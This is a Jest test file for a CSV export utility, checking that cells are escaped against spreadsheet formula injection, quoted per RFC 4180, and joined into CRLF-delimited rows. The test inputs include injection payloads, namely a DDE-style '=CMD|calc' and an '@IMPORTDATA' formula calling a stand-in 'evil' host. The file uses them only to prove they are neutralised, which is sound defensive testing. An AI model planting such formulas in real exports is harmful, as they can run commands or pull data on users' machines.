import { buildCsvDocument, escapeCsvCell } from './csv.util';

describe('csv.util', () => {
  it('escapes cells starting with =, +, -, or @ to block spreadsheet formula injection', () => {
    expect(escapeCsvCell('=SUM(A1:A10)')).toBe("'=SUM(A1:A10)");
    expect(escapeCsvCell('+1+1')).toBe("'+1+1");
    expect(escapeCsvCell('-2+3')).toBe("'-2+3");
    expect(escapeCsvCell('@IMPORTDATA("http://evil")')).toBe(
      `"'@IMPORTDATA(""http://evil"")"`,
    );
    expect(escapeCsvCell('  =CMD|calc')).toBe("'  =CMD|calc");
  });

  it('quotes cells containing commas, quotes, or newlines per RFC 4180', () => {
    expect(escapeCsvCell('Widget, Large')).toBe('"Widget, Large"');
    expect(escapeCsvCell('Box "A"')).toBe('"Box ""A"""');
    expect(escapeCsvCell('Line 1\nLine 2')).toBe('"Line 1\nLine 2"');
  });

  it('leaves safe values untouched and formats null/undefined as empty strings', () => {
    expect(escapeCsvCell('SKU-100')).toBe('SKU-100');
    expect(escapeCsvCell(1250.5)).toBe('1250.5');
    expect(escapeCsvCell('4200.00')).toBe('4200.00');
    expect(escapeCsvCell(null)).toBe('');
    expect(escapeCsvCell(undefined)).toBe('');
  });

  it('builds a CRLF-delimited CSV document with headers and rows', () => {
    const csv = buildCsvDocument(
      ['Name', 'Amount'],
      [
        ['=Evil, Inc.', '100.00'],
        ['Acme Corp', '250.50'],
      ],
    );
    expect(csv).toBe(
      'Name,Amount\r\n"\'=Evil, Inc.",100.00\r\nAcme Corp,250.50\r\n',
    );
  });
});
